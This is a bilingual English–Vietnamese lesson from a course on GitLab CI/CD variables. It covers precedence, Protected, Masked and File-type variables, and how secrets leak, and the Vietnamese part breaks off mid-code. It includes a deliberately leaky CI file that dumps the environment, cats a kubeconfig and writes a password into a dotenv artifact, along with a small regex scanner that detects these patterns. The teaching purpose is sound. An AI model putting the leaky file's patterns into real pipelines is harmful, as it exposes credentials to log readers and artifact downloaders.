<p>The <code>/builds/…</code> path in the output was shortened by the program; a real runner puts the file in its own location. A few documented points: a File-type variable cannot be declared in <code>.gitlab-ci.yml</code>, only in Settings or the API; use File for tools that need a file as input (the documentation's example is the <code>KUBE_CA_PEM</code> certificate). If the project is authorised for a GitLab agent for Kubernetes, GitLab provides its own <code>KUBECONFIG</code> variable; one you define with the same name overrides it. SSH keys as File variables for VPS deploys come in <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-8-3-deploy-vps">lesson 8.3</a>.</p>
<div class="pitfall co-tieu-de"><p><strong>Trap — "base64 the kubeconfig into one line so it can be masked".</strong> A one-line base64 string can indeed pass the Masked conditions. But the job must decode it to use it, and the decoded form is not the stored string: it is not masked. You also lose the benefit of the File type. Avoid it: keep it as File, never <code>cat</code> it, turn on Protected and scope, and give that kubeconfig the narrowest permissions possible.</p></div>

<h3>The paths a variable leaks through</h3>
<div class="lz-map">
<div class="lz-node"><span class="lz-badge">1</span><div class="lz-nbody"><div class="lz-ntitle">Job log</div><div class="lz-nsub"><code>env</code>, <code>printenv</code>, <code>set -x</code>, <code>cat</code> of a secret file, error messages printing parts.</div></div></div>
<div class="lz-node"><span class="lz-badge">2</span><div class="lz-nbody"><div class="lz-ntitle">Debug log</div><div class="lz-nsub"><code>CI_DEBUG_TRACE: "true"</code> prints the content of every variable the job has.</div></div></div>
<div class="lz-node"><span class="lz-badge">3</span><div class="lz-nbody"><div class="lz-ntitle">Artifacts and dotenv</div><div class="lz-nsub">Files the job keeps: pipeline users can download them; log masking does not apply.</div></div></div>
<div class="lz-node"><span class="lz-badge">4</span><div class="lz-nbody"><div class="lz-ntitle">Code running in the job</div><div class="lz-nsub">A stranger's merge request, a dependency, a modified include file.</div></div></div>
<div class="lz-node"><span class="lz-badge">5</span><div class="lz-nbody"><div class="lz-ntitle">Git</div><div class="lz-nsub">A secret written under <code>variables:</code> stays in commit history.</div></div></div>
</div>
<p>GitLab's documentation calls debug logging a serious security risk; when enabled through YAML or the UI, debug logs are restricted to Developer role and above — still a lot of people. On dotenv it says: do not include credentials, API keys or tokens in dotenv files, because pipeline users can access their contents.</p>
<p>Here is a deliberately bad CI file, <code>xau.gitlab-ci.yml</code> ("bad"):</p>
<pre><code class="language-yaml">variables:
  CI_DEBUG_TRACE: "true"
  DB_PASSWORD: "mat-khau-gia-trong-repo"

deploy:
  script:
    - env | sort
    - set -x
    - cat "$KUBECONFIG"
    - cp "$KUBECONFIG" ./kubeconfig
    - echo "DB_URL=postgresql://app:$DB_PASSWORD@db/labflow" &gt;&gt; build.env
  artifacts:
    paths: [.]
    reports:
      dotenv: build.env</code></pre>
<p>The fixed version, <code>sach.gitlab-ci.yml</code> ("clean"):</p>
<pre><code class="language-yaml">deploy:
  environment: production
  rules:
    - if: $CI_COMMIT_BRANCH == $CI_DEFAULT_BRANCH
      when: manual
  script:
    - ./ci/kiem-kube.sh labflow-production
    - echo "IMAGE_TAG=$CI_COMMIT_SHORT_SHA" &gt;&gt; build.env
  artifacts:
    paths: [bao-cao/]
    reports:
      dotenv: build.env</code></pre>
<p>And a small home-made scanner for those patterns. Run <code>node 05-soi-ro-ri.mjs xau.gitlab-ci.yml</code>, then again with <code>sach.gitlab-ci.yml</code>:</p>
<pre><code class="language-javascript">// A home-made scanner for a few leaky patterns in a CI file. Not a GitLab tool.
import fs from 'node:fs';
import yaml from 'js-yaml';

const tep = process.argv[2];
const ci = yaml.load(fs.readFileSync(tep, 'utf8'));
const TEN_BI_MAT = /PASSWORD|TOKEN|SECRET|KEY|KUBECONFIG/;
const luatDong = [
  [/^(env|printenv)(&#92;s|$)/, 'in toàn bộ biến môi trường ra log'],
  [/set -[a-z]*x/, 'set -x in mọi lệnh sau khi mở biến'],
  [/&#92;bcat&#92;b.*&#92;$&#92;{?&#92;w*(KUBECONFIG|KEY|TOKEN)/, 'cat tệp bí mật: nội dung không được che'],
  [/&#92;bcp&#92;b.*&#92;$&#92;{?KUBECONFIG/, 'chép tệp bí mật vào thư mục dự án'],
  [/(PASSWORD|TOKEN|SECRET).*&gt;&gt;?&#92;s*&#92;S+&#92;.env/, 'ghi bí mật vào tệp dotenv'],
];
const loi = [];
const soBien = (noi, bien = {}) =&gt; {
  for (const [k, v] of Object.entries(bien)) {
    if (k === 'CI_DEBUG_TRACE' &amp;&amp; String(v) === 'true') loi.push(&#96;&#36;{noi}: CI_DEBUG_TRACE in mọi biến của job&#96;);
    else if (TEN_BI_MAT.test(k) &amp;&amp; !String(v).startsWith('$')) loi.push(&#96;&#36;{noi}: &#36;{k} ghi thẳng trong repo&#96;);
  }
};
soBien('variables', ci.variables);
for (const [ten, job] of Object.entries(ci)) {
  if (!job?.script) continue;
  soBien(ten, job.variables);
  for (const dong of job.script) {
    for (const [mau, vi] of luatDong) if (mau.test(dong)) loi.push(&#96;&#36;{ten}: "&#36;{dong.slice(0, 22)}…" &#36;{vi}&#96;);
  }
  if (job.artifacts?.paths?.includes('.')) loi.push(&#96;&#36;{ten}: artifacts gói cả thư mục làm việc&#96;);
}
console.log(&#96;--- &#36;{tep.split('/').pop()}: &#36;{loi.length} chỗ rò&#96;);
for (const l of loi) console.log(&#96;  &#36;{l}&#96;);</code></pre>
<div class="out">--- xau.gitlab-ci.yml: 8 chỗ rò
  variables: CI_DEBUG_TRACE in mọi biến của job
  variables: DB_PASSWORD ghi thẳng trong repo
  deploy: "env | sort…" in toàn bộ biến môi trường ra log
  deploy: "set -x…" set -x in mọi lệnh sau khi mở biến
  deploy: "cat "$KUBECONFIG"…" cat tệp bí mật: nội dung không được che
  deploy: "cp "$KUBECONFIG" ./kub…" chép tệp bí mật vào thư mục dự án
  deploy: "echo "DB_URL=postgresq…" ghi bí mật vào tệp dotenv
  deploy: artifacts gói cả thư mục làm việc
--- sach.gitlab-ci.yml: 0 chỗ rò</div>
<p>("chỗ rò" = leak spots.) In order the findings are: debug trace, a password written in the repo, dumping all variables, <code>set -x</code>, <code>cat</code> of a secret file, copying it into the project folder, writing a secret to dotenv, and artifacts packing the whole working directory. The scanner only looks for a few text patterns in <code>script</code> and <code>variables</code>. "0" means no pattern matched, not that the file is safe. It cannot see inside <code>.sh</code> scripts and does not understand <code>include</code>. Real secret scanners belong to the DevSecOps course.</p>
<p>Two syntax details that confuse people. To keep a literal <code>$</code> that GitLab should not treat as a variable, write <code>$$</code>. And <code>after_script</code> runs in a separate shell: variables you <code>export</code> in <code>script</code> are gone there.</p>
<p><strong>Already leaked?</strong> Revoke and reissue the value at the source service <em>first</em>, then update the variable, erase the job log and artifacts (the erase button), and check whether the old value was used. Erasing a log does not bring back a value that was already copied.</p>

<h3>Try it 2: see Protected and scope on your own GitLab</h3>
<p>By clicking: Settings → CI/CD → Variables → Add variable. Through the API (programming interface), so it is repeatable: create a short-lived access token with the <code>api</code> scope, then use <code>tao-bien.sh</code> ("create variables"). The token is read with <code>read -s</code>, so it neither shows on screen nor lands in shell history.</p>
<pre><code class="language-bash">#!/usr/bin/env bash
# Create two FAKE variables through the API. Run inside b74. PROJECT_ID is on the project home page.
set -euo pipefail
: "&#36;{PROJECT_ID:?đặt PROJECT_ID trước}"
read -r -s -p "Access token (scope api): " GITLAB_TOKEN; echo
api="https://gitlab.com/api/v4/projects/$PROJECT_ID/variables"

printf 'apiVersion: v1&#92;nkind: Config&#92;ncurrent-context: gia&#92;n' &gt; kubeconfig-gia.yaml

curl --fail --silent --show-error --header "PRIVATE-TOKEN: $GITLAB_TOKEN" "$api" &#92;
  --form "key=KUBECONFIG" --form "value=&lt;kubeconfig-gia.yaml" &#92;
  --form "variable_type=file" --form "environment_scope=staging" &gt; /dev/null

curl --fail --silent --show-error --header "PRIVATE-TOKEN: $GITLAB_TOKEN" "$api" &#92;
  --form "key=API_TOKEN" --form "value=tok-gia-$(openssl rand -hex 8)" &#92;
  --form "masked=true" --form "protected=true" &gt; /dev/null

rm kubeconfig-gia.yaml
echo "đã tạo 2 biến"</code></pre>
<p>Run the script with <code>PROJECT_ID=12345678 bash tao-bien.sh</code> (use your own project ID).</p>
<p>The two <code>xem-*</code> jobs must exist both on an ordinary branch and on <code>main</code>. A branch pipeline reads the <code>.gitlab-ci.yml</code> of that branch, so pushing only to <code>thu-bien</code> leaves <code>main</code> without these jobs. Follow this order:</p>
<div class="lz-flow">
<div class="lz-step"><span class="lz-k">Step 1</span><span class="lz-t">Branch thu-bien</span><span class="lz-d">Push the test file, read 2 logs on an unprotected branch.</span></div>
<div class="lz-step"><span class="lz-k">Step 2</span><span class="lz-t">Merge into main for now</span><span class="lz-d">Through a merge request; read 2 logs on a protected branch.</span></div>
<div class="lz-step"><span class="lz-k">Step 3</span><span class="lz-t">Edit a variable by API</span><span class="lz-d">While the variables and token still exist.</span></div>
<div class="lz-step"><span class="lz-k">Step 4</span><span class="lz-t">Clean up</span><span class="lz-d">Restore the old CI file, delete variables, revoke the token.</span></div>
</div>
<p><strong>Step 1.</strong> In the <code>labflow</code> repo, record the current commit of <code>main</code> so you can get the old CI file back later, then create the branch (<code>truoc</code> means "before"):</p>
<pre><code class="language-bash">git fetch origin
truoc=$(git rev-parse origin/main)
git switch -c thu-bien origin/main</code></pre>
<p>Replace the content of <code>.gitlab-ci.yml</code> with the file below, commit and <code>git push -u origin thu-bien</code>. The messages mean "co" = present, "KHONG co" = absent:</p>
<pre><code class="language-yaml"># Report only present or absent; never print the value
.xem:
  image: node:22
  script:
    - 'if [ -n "&#36;{KUBECONFIG:-}" ]; then echo "co KUBECONFIG"; else echo "KHONG co KUBECONFIG"; fi'
    - 'if [ -n "&#36;{API_TOKEN:-}" ]; then echo "co API_TOKEN"; else echo "KHONG co API_TOKEN"; fi'

xem-staging:
  extends: .xem
  tags: [jgc-lab]
  environment: staging

xem-production:
  extends: .xem
  tags: [jgc-lab]
  environment: production</code></pre>
<p><strong>Step 2.</strong> Check that <code>main</code> is protected (Settings → Repository → Branch rules). Open a merge request from <code>thu-bien</code> into <code>main</code> and merge it. The <code>main</code> pipeline now runs the two <code>xem-*</code> jobs; if no pipeline appears, go to Build → Pipelines → New pipeline and pick <code>main</code>. You neither need nor should remove the branch protection. Do this only on a practice project: while the test file is on <code>main</code>, the project's real pipeline is replaced.</p>
<div class="callout warn"><p><strong>Not run in this lesson (the authoring machine has no GitLab Runner and does not sign in to GitLab) — on your machine you should see:</strong> on <code>thu-bien</code> (unprotected), <code>xem-staging</code> reports KUBECONFIG present and API_TOKEN absent; <code>xem-production</code> reports both absent. On the protected <code>main</code>: both jobs have API_TOKEN and only <code>xem-staging</code> has KUBECONFIG. <strong>Done when:</strong> the four logs match this description exactly and none contains a value.</p></div>
<p><strong>Step 3.</strong> To edit a variable that has an environment scope through the API, say which entry with <code>filter[environment_scope]</code> (needed when several share one name). Save this as <code>sua-bien.sh</code> ("edit variable") in <code>b74</code>. The <code>GITLAB_TOKEN</code> read inside <code>tao-bien.sh</code> disappeared when that script ended, so this one asks for the token again and creates <code>kubeconfig-moi.yaml</code> itself:</p>
<pre><code class="language-bash">#!/usr/bin/env bash
# Edit the staging-scoped KUBECONFIG entry. Run inside b74.
set -euo pipefail
: "&#36;{PROJECT_ID:?đặt PROJECT_ID trước}"
read -r -s -p "Access token (scope api): " GITLAB_TOKEN; echo

printf 'apiVersion: v1&#92;nkind: Config&#92;ncurrent-context: gia-moi&#92;n' &gt; kubeconfig-moi.yaml

# The response contains the value: it is fake here, so let it print
curl --fail-with-body --silent --show-error --request PUT &#92;
  --header "PRIVATE-TOKEN: $GITLAB_TOKEN" &#92;
  "https://gitlab.com/api/v4/projects/$PROJECT_ID/variables/KUBECONFIG" &#92;
  --form "value=&lt;kubeconfig-moi.yaml" &#92;
  --form "filter[environment_scope]=staging"
echo
rm kubeconfig-moi.yaml</code></pre>
<p>Run <code>PROJECT_ID=12345678 bash sua-bien.sh</code>.</p>
<div class="callout warn"><p><strong>Not run in this lesson (the authoring machine does not call the GitLab API) — on your machine you should see:</strong> the API returns the description of the variable you changed, with scope <code>staging</code>. <strong>Done when:</strong> the returned value contains <code>current-context: gia-moi</code> and the <code>API_TOKEN</code> variable is unchanged.</p></div>
<p><strong>Step 4.</strong> Put the old <code>.gitlab-ci.yml</code> back on <code>main</code>, again through a merge request. Type these commands one by one in the terminal used in step 1 (do not run them as a separate script, since the <code>truoc</code> variable would not carry over):</p>
<pre><code class="language-bash"># Run inside the labflow repo, in the terminal where "truoc" was set
git fetch origin
git switch -c tra-ci origin/main
git checkout "$truoc" -- .gitlab-ci.yml
git commit -m "ci: restore pipeline file"
git push -u origin tra-ci</code></pre>
<p>Open a merge request from <code>tra-ci</code> into <code>main</code> and merge it. Then delete both variables, revoke the token and delete the <code>thu-bien</code> and <code>tra-ci</code> branches. Final check: <code>git fetch origin</code> then <code>git diff "$truoc" origin/main -- .gitlab-ci.yml</code> prints nothing, and <code>main</code> is still protected.</p>

<h3>Three platforms side by side, and cuongthai.com</h3>
<table><thead><tr><th>Question</th><th>GitHub Actions</th><th>Jenkins</th><th>GitLab CI</th></tr></thead><tbody>
<tr><td>Where secrets live</td><td>Repo, org and environment secrets</td><td>Credentials store, global or folder</td><td>Project, group and instance variables</td></tr>
<tr><td>How a job gets them</td><td>Must be declared in the workflow</td><td>Borrowed with <code>withCredentials</code></td><td>Present by default in every eligible job</td></tr>
<tr><td>File secrets</td><td>Write the file yourself</td><td>Secret file</td><td>File-type variable</td></tr>
</tbody></table>
<p>The middle row is the biggest difference: in GitLab the default is "everyone receives it", and you have to narrow it. The Jenkins side was covered in <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-4-2-credentials">lesson 4.2</a>; external secret stores and short-lived tokens in <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-4-4-ben-ngoai">lesson 4.4</a>.</p>
<p><strong>For cuongthai.com</strong> (one VPS, Compose, a deploy script run by hand): secrets sit in a <code>.env</code> file on the VPS, and GitHub Actions only runs lint/typecheck, so CI never needs a production key. That is still enough when one person deploys. CI/CD variables pay off when the pipeline deploys by itself, several people push code, or two or more environments need different values. The price is more to manage: who is Maintainer and which branches are protected.</p>

<h3>How companies do it</h3>
<ul>
<li>Production secrets are Protected and environment-scoped; only a few Maintainers can change them.</li>
<li>Shared values sit on the group, with a note of who owns them and when they are rotated (replaced).</li>
<li>The production deploy runner is separate and protected (<a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-6-3-runner">lesson 6.3</a>).</li>
<li>High-requirement places use an external secrets manager; GitLab's own documentation says variables are less secure than that.</li>
<li>CI file changes are reviewed as code. A strange <code>env</code>, <code>set -x</code> or <code>curl</code> in a merge request means stop, do not press run.</li>
<li>Typical intern tasks: fix a job that is red because a variable is missing, add <code>:?</code> checks at the top of scripts (in YAML, quote the whole line: <code>- ': "&#36;{API_TOKEN:?missing API_TOKEN}"'</code>), remove secrets written in YAML. You usually lack the Maintainer role, so state clearly which variable and scope you need when asking someone to create it. Never send the value in a group chat.</li>
</ul>

<h3>What interviewers ask</h3>
<p><strong>Intern/fresher — "How do Protected and Masked differ?"</strong> Sample answer: Protected decides which pipelines <em>receive</em> the variable (only protected branches or tags); Masked only hides the value in the log of a job that received it. <em>Follow-up:</em> "Why is Masked not enough?" (the job can still send the value elsewhere or print a transformed copy). <em>Common mistake:</em> saying Masked is encryption.</p>
<p><strong>Intern/fresher — "A deploy job reports an empty variable. What do you check?"</strong> Sample answer: whether the variable is Protected and the ref is protected; whether the job's environment matches the scope; the name; merge request pipeline or branch pipeline. <em>Follow-up:</em> "Why not fix it by switching Protected off?" (every branch would get the secret). <em>Common mistake:</em> printing the variable to the log to look.</p>
<p><strong>1–2 years — "YAML and Settings define the same name. Which wins, and why does it matter?"</strong> Sample answer: Settings wins; pipeline variables are stronger still. It explains "the file says one thing, the job does another" bugs. <em>Follow-up:</em> "Why restrict who may pass pipeline variables?" (they can change where a secret is sent or how a script behaves). <em>Common mistake:</em> assuming the file in Git always has the last word.</p>
<p><strong>3+ years — "Design how a pipeline gets its kubeconfig."</strong> Sample answer: File-type variables, one per environment by scope, production Protected on a dedicated runner, an identity limited to a namespace; better still, store no long-lived key (GitLab agent for Kubernetes, or short-lived tokens through OIDC). <em>Follow-up:</em> "Why is a Maintainer still a risk?" (they can change variables, protected branches and the pipeline). <em>Common mistake:</em> one admin kubeconfig for every environment.</p>

<h3>🧪 Practice (15–20 min)</h3>
<div class="callout ok"><ol>
<li>Run <code>01-ai-thay-gi.mjs</code>. Delete the <code>NODE_ENV</code> line in <code>kho-bien.yml</code>, predict the new value for the <code>test</code> job, run again.</li>
<li>Add a made-up password of your own to <code>gia-tri-thu.json</code>, predict whether it can be masked, run <code>02-che-duoc-khong.mjs</code>.</li>
<li>Run <code>04-bien-kieu-tep.mjs</code>. Change <code>current-context</code> in the program to <code>labflow-production</code> (and the context name under <code>contexts</code>) and watch the two script calls swap results.</li>
<li>Run the scanner on the <code>.gitlab-ci.yml</code> of your own <code>labflow</code> project.</li>
<li>Do "Try it 2" on GitLab.com.</li>
</ol><p><strong>Done when:</strong> in step 1 the <code>test</code> job prints <code>NODE_ENV     test  &lt;- yml chung</code>; in step 3 the call expecting <code>labflow-production</code> reports the right cluster; in step 5 the four logs match the description and no value is exposed.</p></div>

<h3>🗂 Key terms</h3>
<div class="kv-grid">
<div class="kv"><span class="k">precedence</span><span class="v">The rule for which variable wins when names collide.</span></div>
<div class="kv"><span class="k">protected variable</span><span class="v">Reaches only pipelines of protected branches or tags.</span></div>
<div class="kv"><span class="k">masked</span><span class="v">Value replaced by [MASKED] in logs, if it meets the conditions.</span></div>
<div class="kv"><span class="k">file type variable</span><span class="v">Value written to a temporary file; the variable holds the path.</span></div>
<div class="kv"><span class="k">environment scope</span><span class="v">The variable reaches only jobs with a matching environment.</span></div>
<div class="kv"><span class="k">pipeline variable</span><span class="v">Passed when the pipeline is created; overrides even project variables.</span></div>
<div class="kv"><span class="k">kubeconfig</span><span class="v">Cluster address, identity and context for kubectl.</span></div>
</div>

<h3>📌 Summary</h3>
<ul>
<li>YAML variables are visible to every repo reader; secrets belong in Settings or an external store.</li>
<li>Pipeline variables beat project, project beats group, group beats instance, and all of them beat YAML.</li>
<li>Protected decides who receives a variable; environment scope only picks the right entry.</li>
<li>Masked needs a single line, no spaces, 8+ characters, and hides only the exact stored string.</li>
<li>File variables hand over a path, which suits kubeconfig; <code>cat</code> on that file leaks it.</li>
<li>Check logs, debug trace, artifacts, dotenv and all code running in the job; if leaked, revoke first.</li>
</ul>

<a class="link-card" href="https://docs.gitlab.com/ci/variables/" target="_blank" rel="noopener">
  <span class="lc-ico">🔑</span>
  <span class="lc-body"><span class="lc-title">GitLab — CI/CD variables</span><span class="lc-sub">Precedence, masking conditions, Protected and File-type variables.</span></span>
</a>
<a class="link-card" href="https://docs.gitlab.com/ci/pipeline_security/" target="_blank" rel="noopener">
  <span class="lc-ico">🛡</span>
  <span class="lc-body"><span class="lc-title">GitLab — Pipeline security</span><span class="lc-sub">Keeping secrets in pipelines and why to consider a secrets manager.</span></span>
</a>
<a class="link-card" href="https://docs.gitlab.com/ci/variables/dotenv_variables/" target="_blank" rel="noopener">
  <span class="lc-ico">📄</span>
  <span class="lc-body"><span class="lc-title">GitLab — dotenv variables</span><span class="lc-sub">Passing variables between jobs, with the warning about secrets.</span></span>
</a>
<a class="link-card" href="https://docs.gitlab.com/api/project_level_variables/" target="_blank" rel="noopener">
  <span class="lc-ico">🧰</span>
  <span class="lc-body"><span class="lc-title">GitLab API — project variables</span><span class="lc-sub">Parameters for creating and editing variables, including scope filtering.</span></span>
</a>
<a class="link-card" href="https://github.com/advisories/GHSA-mrrh-fwg8-r2c3" target="_blank" rel="noopener">
  <span class="lc-ico">⚠️</span>
  <span class="lc-body"><span class="lc-title">Advisory CVE-2025-30066</span><span class="lc-sub">An action with injected code exposed secrets in CI logs.</span></span>
</a>
</div>
<div class="ml-vi">
<span class="eyebrow">Chương 7 · Bài 7.4 · biến CI/CD của GitLab</span>
<h2>Một biến CI/CD chỉ an toàn khi bạn biết job nào nhận nó, ai ghi đè được nó, và nó có thể lọt ra bằng đường nào</h2>
<p class="lead">Bài này trả lời: đặt biến ở tầng project, group hay instance; vì sao job deploy bỗng "không thấy" bí mật; ô <em>Masked</em> (che trong log) che được gì và không che được gì; cất kubeconfig (tệp đăng nhập cụm Kubernetes) thế nào. Học xong bạn đoán đúng một job nhận giá trị nào, và soát được các chỗ rò trong một <code>.gitlab-ci.yml</code>.</p>

<p>Tình huống tuần đầu thực tập: job <code>deploy-production</code> đỏ với dòng "thiếu KUBECONFIG". Bạn vào Settings và thấy biến <code>KUBECONFIG</code> nằm đó, rõ ràng. Anh chị trong đội hỏi lại ba câu: biến có bật <em>Protected</em> không, nhánh đang chạy có được bảo vệ không, và job khai <code>environment</code> nào. Bài này giúp bạn tự trả lời được cả ba.</p>

<div class="callout ok"><p>↪ Đã học ở <a href="/courses/github-actions/learn?lessonSlug=ga-6-1-che-bi-mat">GitHub Actions 6.1 — che bí mật</a>: che log là tìm đúng chuỗi đã lưu rồi thay bằng dấu che; giá trị đã bị biến đổi thì lọt.</p></div>
<p><a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-6-1-neu-da-hoc-gha">Bài 6.1</a> của khoá này đã giới thiệu <em>Protected</em> và <em>environment scope</em> (phạm vi môi trường). Bài này đi vào luật đầy đủ của GitLab: ba tầng, thứ tự thắng thua, điều kiện của Masked, biến kiểu File và các đường rò.</p>

<p>Cần có sẵn: thư mục <code>jgc-lab</code> đã cài <code>js-yaml</code>, project <code>labflow</code> và runner tag <code>jgc-lab</code> từ <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-0-1-lab">bài 0.1</a>; Node 22 trở lên; <code>bash</code> (Windows dùng WSL hoặc Git Bash); <code>kubectl</code> (công cụ dòng lệnh của Kubernetes, cài theo trang chính thức — bài này không cần cụm nào). Tạo thư mục <code>jgc-lab/b74</code>; mọi tệp của bài nằm cạnh nhau trong đó.</p>

<h3>Biến CI/CD là gì, và nó tới job bằng cách nào</h3>
<p><strong>Biến CI/CD</strong> (CI/CD variable) là một cặp tên và giá trị mà GitLab đưa vào môi trường của job. Trong <code>script</code> bạn đọc nó như biến môi trường bình thường: <code>$API_TOKEN</code>. Liên tưởng: <code>.gitlab-ci.yml</code> là tờ lịch trực dán công khai ở hành lang, ai vào được kho mã đều đọc được. Biến trong Settings là phong bì cất trong tủ của quản lý, tới ca mới phát cho đúng người.</p>
<p>Vì vậy có một luật đầu tiên: giá trị ghi trong khoá <code>variables:</code> của tệp YAML thì <strong>không phải bí mật</strong>. Tài liệu GitLab nói rõ: biến trong <code>.gitlab-ci.yml</code> hiện ra với mọi người truy cập được repository (kho mã). Cổng, tên môi trường, địa chỉ registry (kho gói) thì ghi ở đó được. Mật khẩu thì không.</p>
<div class="kv-grid">
<div class="kv"><span class="k">variables: trong YAML</span><span class="v">Nằm trong Git, ai đọc repo đều thấy, đi qua review. Dành cho cấu hình thường.</span></div>
<div class="kv"><span class="k">Biến trong Settings → CI/CD → Variables</span><span class="v">Không nằm trong Git. Có các ô Protected, Masked, kiểu Variable/File, environment scope.</span></div>
<div class="kv"><span class="k">pipeline variable (biến truyền lúc chạy)</span><span class="v">Nhập khi bấm "New pipeline", qua lịch, API hoặc trigger.</span></div>
<div class="kv"><span class="k">predefined variable (biến có sẵn)</span><span class="v">GitLab tự đặt, tên bắt đầu bằng <code>CI_</code>, ví dụ <code>CI_COMMIT_BRANCH</code>.</span></div>
</div>

<h3>Ba tầng cất biến: project, group, instance</h3>
<p><strong>Project</strong> là một repo. <strong>Group</strong> là thư mục chứa nhiều project (giống một phòng ban). <strong>Instance</strong> là cả máy chủ GitLab của công ty. Đặt biến ở tầng cao thì nhiều project cùng nhận, giống nội quy của cả toà nhà so với nội quy của một phòng.</p>
<table><thead><tr><th>Tầng</th><th>Ai tạo được</th><th>Ai nhận</th><th>Hợp với</th></tr></thead><tbody>
<tr><td>Project</td><td>Thành viên vai trò Maintainer (người bảo trì)</td><td>Pipeline của project đó</td><td>Mật khẩu CSDL, kubeconfig của riêng app</td></tr>
<tr><td>Group</td><td>Thành viên vai trò Owner (chủ sở hữu) của group</td><td>Mọi project trong group, kể cả trong subgroup (group con)</td><td>Tài khoản đẩy gói dùng chung của đội</td></tr>
<tr><td>Instance</td><td>Quản trị viên máy chủ GitLab</td><td>Mọi project trên máy chủ</td><td>Địa chỉ proxy, kho npm nội bộ</td></tr>
</tbody></table>
<p>Càng cao càng nhiều người dùng chung, nên càng ít nên chứa bí mật. Một token đặt ở instance thì project của một đội khác cũng đọc được.</p>

<h3>Trùng tên thì ai thắng</h3>
<p>Cùng tên <code>LOG_LEVEL</code> có thể khai ở nhiều nơi. GitLab có một thứ tự ưu tiên (precedence) cố định. Từ trên xuống, tầng trên đè tầng dưới:</p>
<div class="lz-stack">
<div class="lz-layer"><span class="lz-k">1 (mạnh nhất)</span><span class="lz-v">Biến do chính sách bảo mật bắt buộc chạy (pipeline/scan execution policy) đặt</span></div>
<div class="lz-layer"><span class="lz-k">2</span><span class="lz-v">Biến nhập tay khi chạy một job thủ công</span></div>
<div class="lz-layer"><span class="lz-k">3</span><span class="lz-v">Pipeline variable: trang chạy pipeline, lịch, API, trigger, pipeline thượng nguồn</span></div>
<div class="lz-layer"><span class="lz-k">4 → 6</span><span class="lz-v">Settings: project, rồi group (group con gần nhất thắng), rồi instance</span></div>
<div class="lz-layer"><span class="lz-k">7</span><span class="lz-v">Biến từ báo cáo dotenv của job đứng trước</span></div>
<div class="lz-layer"><span class="lz-k">8</span><span class="lz-v"><code>.gitlab-ci.yml</code>: rules:variables, biến của job, workflow:rules:variables, biến chung</span></div>
<div class="lz-layer"><span class="lz-k">9 → 10</span><span class="lz-v">Biến deployment, rồi biến có sẵn <code>CI_…</code></span></div>
</div>
<p>Chỗ làm người mới bất ngờ: <strong>biến trong Settings mạnh hơn biến trong tệp YAML</strong>. Bạn đọc tệp thấy <code>NODE_ENV: test</code>, nhưng job vẫn chạy với giá trị khác, vì ai đó đã đặt <code>NODE_ENV</code> trong Settings. (<em>dotenv</em> là tệp gồm các dòng <code>TÊN=giá trị</code> mà một job xuất ra để job sau nhận làm biến.)</p>

<h3>Chạy thử 1: đoán xem mỗi job nhận gì</h3>
<p>Máy bạn không cần GitLab cho bước này. Tệp <code>kho-bien.yml</code> đóng vai các ô Settings, mọi giá trị đều giả:</p>
<pre><code class="language-yaml"># KHO BIẾN GIẢ: thay cho các ô Settings → CI/CD → Variables. Không có bí mật thật.
instance:
  - { key: NPM_REGISTRY, value: 'https://npm.cong-ty.example' }
  - { key: LOG_LEVEL, value: warn }
group:
  - { key: LOG_LEVEL, value: info }
  - { key: REGISTRY_USER, value: ci-labflow }
project:
  - { key: LOG_LEVEL, value: debug }
  - { key: NODE_ENV, value: production }
  - { key: KUBECONFIG, value: kubeconfig-STAGING, scope: staging, type: file }
  - { key: KUBECONFIG, value: kubeconfig-PROD, scope: production, type: file, protected: true }
  - { key: DB_PASSWORD, value: mat-khau-gia-prod, scope: production, protected: true }</code></pre>
<p>Còn đây là <code>labflow.gitlab-ci.yml</code>, một pipeline có job test và hai job deploy:</p>
<pre><code class="language-yaml">stages: [test, deploy]

default:
  image: node:22
  tags: [jgc-lab]

variables:
  NODE_ENV: test
  LOG_LEVEL: error

test:
  stage: test
  script:
    - ./ci/test.sh

deploy-staging:
  stage: deploy
  environment: staging
  script:
    - ./ci/kiem-kube.sh labflow-staging

deploy-production:
  stage: deploy
  environment: production
  rules:
    - if: $CI_COMMIT_BRANCH == $CI_DEFAULT_BRANCH
      when: manual
  script:
    - ./ci/kiem-kube.sh labflow-production</code></pre>
<p><code>environment: staging</code> là nhãn cho biết job deploy vào môi trường nào (staging = môi trường tập dượt giống thật; production = môi trường người dùng thật). <code>when: manual</code> nghĩa là job chờ người bấm. Lưu chương trình <code>01-ai-thay-gi.mjs</code>:</p>
<pre><code class="language-javascript">// MÔ PHỎNG: mỗi job nhận biến nào, giá trị lấy từ tầng nào. Không phải mã của GitLab.
import fs from 'node:fs';
import yaml from 'js-yaml';

console.log('MÔ PHỎNG (không phải GitLab thật) — quy tắc theo docs.gitlab.com/ci/variables');
const doc = (t) =&gt; yaml.load(fs.readFileSync(new URL(t, import.meta.url), 'utf8'));
const kho = doc('kho-bien.yml');
const ci = doc('labflow.gitlab-ci.yml');

// thấp trước, cao sau: cái ghi sau đè cái ghi trước
function bienCuaJob(ten, refBaoVe) {
  const job = ci[ten];
  const ket = new Map();
  const dat = (key, value, tu) =&gt; ket.set(key, { value, tu });
  for (const [k, v] of Object.entries(ci.variables ?? {})) dat(k, v, 'yml chung');
  for (const [k, v] of Object.entries(job.variables ?? {})) dat(k, v, 'yml job');
  for (const tang of ['instance', 'group', 'project']) {
    for (const b of kho[tang]) {
      if (b.protected &amp;&amp; !refBaoVe) continue; // protected: chỉ ref được bảo vệ
      if (b.scope &amp;&amp; b.scope !== job.environment) continue; // phạm vi môi trường
      dat(b.key, b.value, tang);
    }
  }
  return ket;
}

const canXem = ['NODE_ENV', 'LOG_LEVEL', 'KUBECONFIG', 'DB_PASSWORD'];
const caThu = [
  ['test', 'feature/dat-phong', false],
  ['deploy-staging', 'feature/dat-phong', false],
  ['deploy-production', 'main', true],
  ['deploy-production', 'main (quên bảo vệ)', false],
];
for (const [job, ref, baoVe] of caThu) {
  console.log(&#96;&#92;n&#36;{job} @ &#36;{ref}&#96;);
  const ket = bienCuaJob(job, baoVe);
  for (const k of canXem) {
    const b = ket.get(k);
